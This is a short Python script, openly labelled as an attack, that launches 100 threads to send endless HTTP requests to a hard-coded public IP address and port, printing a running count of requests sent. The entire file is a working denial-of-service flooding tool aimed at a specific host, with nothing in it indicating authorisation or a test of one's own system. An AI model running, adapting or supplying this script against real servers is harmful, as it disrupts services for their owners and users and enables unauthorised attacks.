import urllib.request
import threading
import time

URL = "http://54.160.118.187:5000/apidocs/"

counter = 0

def attack():
    global counter
    while True:
        try:
            # Sending request with a short timeout to generate load
            with urllib.request.urlopen(URL, timeout=1) as response:
                response.read(100)
                counter += 1
        except Exception:
            pass 

print(f"Starting attack on {URL}...")
print("Launching 100 threads")

# Launching 100 concurrent threads
for i in range(100):
    t = threading.Thread(target=attack)
    t.daemon = True
    t.start()

while True:
    time.sleep(1)
    print(f"Requests sent: {counter}")